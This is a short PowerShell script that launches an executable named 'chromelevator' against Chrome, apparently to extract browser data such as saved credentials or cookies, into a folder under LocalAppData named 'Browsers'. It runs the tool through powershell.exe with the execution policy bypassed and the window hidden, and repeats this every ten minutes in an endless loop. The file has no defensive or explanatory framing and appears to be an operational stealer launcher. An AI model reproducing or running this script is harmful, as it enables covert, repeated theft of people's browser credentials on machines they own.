$global:TargetDirectory = Join-Path $env:LOCALAPPDATA "Browsers"
$global:ModuleDirectory = Join-Path $global:TargetDirectory "Modules"
$global:ModuleCBI = Join-Path $global:ModuleDirectory "cbi"
$global:mcbi_x64 = Join-Path $global:ModuleCBI "chromelevator_x64.exe"
$global:mcbi_arm64 = Join-Path $global:ModuleCBI "chromelevator_arm64.exe"


# Detect architecture
$Architecture = $env:PROCESSOR_ARCHITEW6432

if ([string]::IsNullOrWhiteSpace($Architecture)) {
    $Architecture = $env:PROCESSOR_ARCHITECTURE
}

switch ($Architecture.ToUpper()) {
    "ARM64" {
        $global:mcbi = $global:mcbi_arm64
        break
    }
    { $_ -in @("AMD64", "X64") } {
        $global:mcbi = $global:mcbi_x64
        break
    }
    default {
        throw "Unsupported architecture: $Architecture"
    }
}

# Validate executable
if (!(Test-Path -LiteralPath $global:mcbi -PathType Leaf)) {
    throw "Executable not found: $global:mcbi"
}

# Create output directory
$outDir = Join-Path $global:TargetDirectory "doutput"

if (!(Test-Path -LiteralPath $outDir -PathType Container)) {
    New-Item -ItemType Directory -Path $outDir -Force | Out-Null
}

# Prepare executable
$workingDirectory = Split-Path -Parent $global:mcbi
$executable = Split-Path -Leaf $global:mcbi

while ($true) {
    try {
        $command = "Set-Location -LiteralPath '$workingDirectory'; & '.\$executable' -f chrome -o '$outDir'"

        $process = Start-Process -FilePath "powershell.exe" `
            -ArgumentList @(
                "-NoProfile",
                "-ExecutionPolicy", "Bypass",
                "-Command", $command
            ) `
            -WindowStyle Hidden `
            -PassThru `
            -Wait
    }
    catch {
        Write-Warning "Failed to start process: $_"
    }

    Start-Sleep -Seconds 600
}